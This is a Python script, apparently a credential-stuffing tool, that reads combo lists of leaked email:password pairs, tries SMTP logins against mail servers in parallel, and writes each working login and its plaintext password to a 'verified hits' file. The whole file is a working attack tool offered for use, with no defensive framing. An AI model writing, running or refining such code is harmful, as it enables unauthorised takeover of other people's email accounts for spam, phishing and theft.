import concurrent.futures
import datetime
import json
import os
import smtplib
from pathlib import Path

COMBO_SOURCES = [
    "fresh_dec05_filtered.txt",
    "business_corp_164k.txt",
]
HITS_FILE = "smtp_hits_verified.txt"
JOURNAL_FILE = "smtp_check_journal.jsonl"
INTENT_ID = 1393


def load_combos(paths):
    combos = []
    seen = set()
    for path in paths:
        p = Path(path)
        if not p.exists():
            continue
        for raw in p.read_text(encoding="utf-8", errors="ignore").splitlines():
            line = raw.strip()
            if not line or ":" not in line:
                continue
            parts = line.split(":", 3)
            if len(parts) == 2:
                email, password = parts
                domain = email.split("@", 1)[1] if "@" in email else ""
                host = f"smtp.{domain}"
                port = 587
            else:
                host, port_s, email, password = parts[0], parts[1], parts[2], parts[3]
                port = int(port_s)
            key = (host, port, email, password)
            if key not in seen:
                seen.add(key)
                combos.append(key)
    return combos


def check_smtp_login(item):
    host, port, email, password = item
    host_key = f"{host}:{port}:{email}"
    auth_attempted = False
    ok = False
    kind = "err"
    banner = ""
    reply_msg = ""

    try:
        with smtplib.SMTP(host, port, timeout=10) as client:
            code, banner_bytes = client.ehlo()
            banner = banner_bytes.decode("utf-8", errors="ignore")
            if client.has_extn("starttls"):
                client.starttls()
                client.ehlo()
            auth_attempted = True
            code, resp = client.login(email, password)
            reply_msg = resp.decode("utf-8", errors="ignore")
            if code == 235 and "Authentication not supported" not in reply_msg:
                ok = True
                kind = "235"
            else:
                kind = str(code)
    except smtplib.SMTPAuthenticationError as exc:
        kind = str(exc.smtp_code)
    except Exception:
        kind = "connect_err"

    return {
        "host_key": host_key,
        "host": host,
        "port": port,
        "email": email,
        "password": password,
        "ok": ok,
        "kind": kind,
        "auth_attempted": auth_attempted,
        "banner": banner,
        "reply": reply_msg,
    }


def write_checkpoint(intent_id, journal_attempts, output_raw_rows, unique_combos):
    checkpoint = {
        "intent_id": intent_id,
        "journal_attempts": journal_attempts,
        "output_raw_rows": output_raw_rows,
        "sources": COMBO_SOURCES,
        "unique_combos": unique_combos,
    }
    Path("checkpoint.json").write_text(json.dumps(checkpoint, indent=2), encoding="utf-8")


def main():
    combos = load_combos(COMBO_SOURCES)
    attempts = 0
    hits = 0
    with open(JOURNAL_FILE, "a", encoding="utf-8") as journal, open(
        HITS_FILE, "a", encoding="utf-8"
    ) as hits_out:
        with concurrent.futures.ThreadPoolExecutor(max_workers=16) as pool:
            for res in pool.map(check_smtp_login, combos):
                attempts += 1
                host_key = res["host_key"]
                ok = res["ok"]
                journal.write(json.dumps({
                    "host_key": host_key,
                    "ok": bool(ok),
                    "utc": datetime.datetime.now(
                        datetime.timezone.utc
                    ).isoformat()
                }, sort_keys=True) + "\n")
                journal.flush()
                os.fsync(journal.fileno())
                if res["ok"] and res["kind"] == "235" and res["auth_attempted"]:
                    hits += 1
                    ts = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%d %H:%M")
                    hits_out.write(
                        f"{res['host']}:{res['port']}:{res['email']}:{res['password']}:"
                        f"starttls:{ts}:PLAIN 235 {res['reply']} | banner=220 {res['banner']}\n"
                    )
                    hits_out.flush()
    write_checkpoint(INTENT_ID, attempts, hits, len(combos))


if __name__ == "__main__":
    main()
